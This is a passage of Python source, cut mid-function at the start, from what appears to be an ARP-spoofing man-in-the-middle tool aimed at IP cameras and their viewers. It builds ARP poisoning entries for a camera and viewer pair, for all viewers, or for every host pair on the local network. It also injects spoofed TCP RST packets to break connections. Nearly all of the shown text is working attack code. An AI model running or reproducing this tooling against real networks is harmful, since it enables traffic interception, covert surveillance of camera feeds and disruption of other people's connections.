            self._send_entries(entries)
            self._send_entries(entries)
            if added and self.on_new_host is not None:
                self.on_new_host(host_ip, host_mac)
        except Exception:
            pass


def send_tcp_reset(
    *,
    interface_name: str,
    src_mac: str,
    dst_mac: str,
    src_ip: str,
    dst_ip: str,
    src_port: int,
    dst_port: int,
    seq: int,
) -> bool:
    """
    Send a spoofed TCP RST through the interface while the ARP MITM is active.
    """
    if not _is_usable_mac(src_mac) or not _is_usable_mac(dst_mac):
        return False
    packet = (
        Ether(src=src_mac, dst=dst_mac)
        / IP(src=src_ip, dst=dst_ip)
        / TCP(sport=int(src_port), dport=int(dst_port), seq=int(seq), flags="R")
    )
    try:
        sendp(packet, iface=interface_name, verbose=False)
        return True
    except Exception:
        return False


def build_pair_entries(
    interfaces: Iterable[ArpInterface],
    camera_ip: str,
    camera_mac: str,
    viewer_ip: str,
    viewer_mac: str,
) -> list[ArpPoisonEntry]:
    interface = find_interface_for_ip(interfaces, camera_ip)
    if interface is None:
        raise ArpError(f"The target {camera_ip} is not on-link on the selected interface")
    if find_interface_for_ip([interface], viewer_ip) is None:
        raise ArpError(
            f"The viewer {viewer_ip} is not on the same subnet as camera {camera_ip}"
        )
    return [
        ArpPoisonEntry(interface.name, viewer_ip, viewer_mac, camera_ip, camera_mac),
        ArpPoisonEntry(interface.name, camera_ip, camera_mac, viewer_ip, viewer_mac),
    ]


def build_all_viewer_entries(
    interface: ArpInterface,
    camera_ip: str,
    camera_mac: str,
    hosts: dict[str, str],
) -> list[ArpPoisonEntry]:
    entries: list[ArpPoisonEntry] = []
    for host_ip, host_mac in hosts.items():
        if host_ip in (camera_ip, interface.ipv4):
            continue
        if host_mac == camera_mac or host_mac == interface.mac:
            continue
        entries.append(
            ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac)
        )
        entries.append(
            ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac)
        )
    return entries


def build_network_entries(
    interface: ArpInterface,
    hosts: dict[str, str],
    *,
    excluded_ips: Iterable[str] = (),
) -> list[ArpPoisonEntry]:
    """
    Build full-duplex ARP poisoning entries for every discovered local host
    pair so traffic between any two hosts traverses the interface.
    """
    excluded = {str(ip) for ip in excluded_ips if ip}
    usable = {
        host_ip: host_mac.lower()
        for host_ip, host_mac in hosts.items()
        if host_ip
        and host_ip not in excluded
        and host_ip != interface.ipv4
        and _is_usable_mac(host_mac)
        and host_mac.lower() != interface.mac.lower()
    }
    entries: list[ArpPoisonEntry] = []
    for target_ip, target_mac in usable.items():
        for claimed_ip, claimed_mac in usable.items():
            if target_ip == claimed_ip:
                continue
            entries.append(
                ArpPoisonEntry(
                    interface.name,
                    target_ip,
                    target_mac,
                    claimed_ip,
                    claimed_mac,
                )
            )
    return entries
